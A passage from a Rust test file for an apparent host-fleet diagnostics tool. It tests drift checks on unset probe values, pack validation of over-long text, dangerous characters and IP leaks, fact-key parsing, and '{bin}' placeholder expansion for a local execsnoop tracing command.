        host: host.to_owned(),
        online: true,
        facts: Some(HostFacts {
            host: host.to_owned(),
            probes: value
                .map(|v| ("cfg".to_owned(), v.to_owned()))
                .into_iter()
                .collect(),
            ..HostFacts::default()
        }),
        ..HostSnapshot::default()
    };
    let messages = |assert: &str, values: [Option<&str>; 2]| -> Vec<String> {
        let raw = format!("schema = 1\n[doctor.r]\nfact = \"probe.cfg\"\nassert = {assert}\n");
        let cfg: UserConfig = toml::from_str(&raw).unwrap();
        let hosts = [snap("a", values[0]), snap("b", values[1])];
        let report = evaluate_doctor(&cfg.doctor, &hosts, &RepoContext::default());
        report.findings.into_iter().map(|f| f.message).collect()
    };
    let same = "{ kind = \"same-fleet\" }";
    for missing in [[None, None], [Some(""), Some("")], [None, Some("")]] {
        let found = messages(same, missing);
        assert_eq!(found.len(), 1, "{missing:?}");
        assert!(found[0].contains("unset on all hosts"), "{found:?}");
        assert_eq!(
            messages("{ kind = \"present\", value = true }", missing).len(),
            2
        );
        assert_eq!(
            messages("{ kind = \"present\", value = false }", missing),
            [""; 0]
        );
        assert_eq!(
            messages("{ kind = \"eq\", value = \"\" }", missing),
            [""; 0]
        );
        for bound in ["min", "max"] {
            let found = messages(&format!("{{ kind = \"{bound}\", value = \"1\" }}"), missing);
            assert!(
                found.len() == 2 && found[0].contains("a=unset"),
                "{found:?}"
            );
        }
    }
    assert_eq!(
        messages(same, [Some("abc"), Some("")]),
        ["drift probe.cfg: a=abc | b=unset"]
    );
    assert_eq!(messages(same, [Some("abc"), Some("abc")]), [""; 0]);
    // `none` is an observed state (`default = "none"`), not a missing fact.
    assert_eq!(messages(same, [Some("none"), Some("none")]), [""; 0]);

    let mut expects_empty = snap("a", None);
    expects_empty.config = toml::from_str("probes = { cfg = \"\" }").unwrap();
    let report = evaluate_doctor(&IndexMap::new(), &[expects_empty], &RepoContext::default());
    assert_eq!(report.findings.len(), 0, "{:?}", report.findings);

    // Literal "unset" probe value must NOT satisfy an expected empty/absent host probe.
    let mut literal_unset = snap("a", Some("unset"));
    literal_unset.config = toml::from_str("probes = { cfg = \"\" }").unwrap();
    let report = evaluate_doctor(&IndexMap::new(), &[literal_unset], &RepoContext::default());
    assert_eq!(report.findings.len(), 1, "{:?}", report.findings);
}

#[test]
fn typed_validation_issue_kinds_fact_ref_and_dangling_root_group() {
    use routier_core::merge::{CompiledCatalog, ResolvedGroup};
    use routier_core::types::{FactRef, HwFact};
    use routier_core::validate::ValidationIssueKind;

    // 1. ValidationIssueKind distinguishes DangerousChar, TextTooLong, and Leak cleanly.
    let bad = parse_pack(&format!(
        "schema = 1\n\
         [pack]\n\
         id = \"bad/pack\"\n\
         version = \"0.1.0\"\n\
         description = \"{0} 10.0.0.1 \u{202E}\"\n",
        "x".repeat(210),
    ));
    let report = validate_pack(&bad, &LeakScanContext::default());
    let kinds: Vec<ValidationIssueKind> = report.issues.iter().map(|i| i.kind).collect();
    assert!(kinds.contains(&ValidationIssueKind::TextTooLong));
    assert!(kinds.contains(&ValidationIssueKind::DangerousChar));
    assert!(kinds.contains(&ValidationIssueKind::Leak));

    // 2. FactKey::parsed covers every FactRef variant and rejects malformed strings.
    assert_eq!(
        FactKey::parse("tool.rustc.version").unwrap().parsed(),
        Some(FactRef::ToolVersion("rustc"))
    );
    assert_eq!(
        FactKey::parse("tool.git.present").unwrap().parsed(),
        Some(FactRef::ToolPresent("git"))
    );
    assert_eq!(
        FactKey::parse("probe.layr").unwrap().parsed(),
        Some(FactRef::Probe("layr"))
    );
    assert_eq!(
        FactKey::parse("sysctl.kernel.nmi_watchdog")
            .unwrap()
            .parsed(),
        Some(FactRef::Sysctl("kernel.nmi_watchdog"))
    );
    assert_eq!(
        FactKey::parse("env.DEBUGINFOD_URLS").unwrap().parsed(),
        Some(FactRef::Env("DEBUGINFOD_URLS"))
    );
    assert_eq!(
        FactKey::parse("hw.threads").unwrap().parsed(),
        Some(FactRef::Hw(HwFact::Threads))
    );
    // All built-in probe recipes must reject empty text (relied on by failed-probe handling).
    for recipe in routier_core::builtin_probes::BUILTIN_PROBES {
        assert_eq!(
            recipe.parse_output(""),
            routier_core::builtin_probes::ProbeParseOutcome::IdentityMismatch,
            "builtin probe {:?} accepted empty output",
            recipe.id
        );
    }

    // 3. root_group_of stops before a dangling unknown parent on un-normalized catalogs.
    let mut cat = CompiledCatalog::default();
    cat.groups.insert(
        "child".to_owned(),
        ResolvedGroup {
            id: "child".to_owned(),
            parent: Some("missing-parent".to_owned()),
            title: "Child".to_owned(),
            rank: 10,
            provenance: Vec::new(),
        },
    );
    assert_eq!(cat.root_group_of("child"), "child");

    // 4. `{bin}` placeholder in intent `run` expands to observed `bin_name`.
    let pack = parse_pack(
        r#"
schema = 1
[pack]
id = "std/test"
version = "0.1.0"
[groups]
debug = { title = "Debug" }
[tools]
execsnoop = { in = "debug", bin = ["execsnoop", "execsnoop-bpfcc"] }
[intents.debug]
title = "Debug"
[intents.debug.pick]
execsnoop = { for = "trace exec", run = ["sudo timeout -s INT 10 {bin}"] }
"#,
    );
    let cat = compile_catalog(
        &[PackLayer {
            source: "std/test".to_owned(),
            trust: LayerTrust::BuiltIn,
            pack: &pack,
        }],
        &UserConfig::default(),
        None,
    );
    let mut local = HostFacts {
        host: "deb".to_owned(),
        os: "linux".to_owned(),
        arch: "x86_64".to_owned(),
        ..HostFacts::default()
    };
    local.tools.insert(
        "execsnoop".to_owned(),
        ToolObservation {
            status: ToolStatus::Present,
            bin_name: Some("execsnoop-bpfcc".to_owned()),
            ..ToolObservation::default()
        },
    );
    let eval = evaluate_intent(
        resolve_intent(&cat, "debug").unwrap(),
        &local,
        &RepoContext::default(),
        &BTreeMap::new(),
    );
    assert_eq!(
        eval.picks[0].run,
        vec!["sudo timeout -s INT 10 execsnoop-bpfcc"]
    );
}
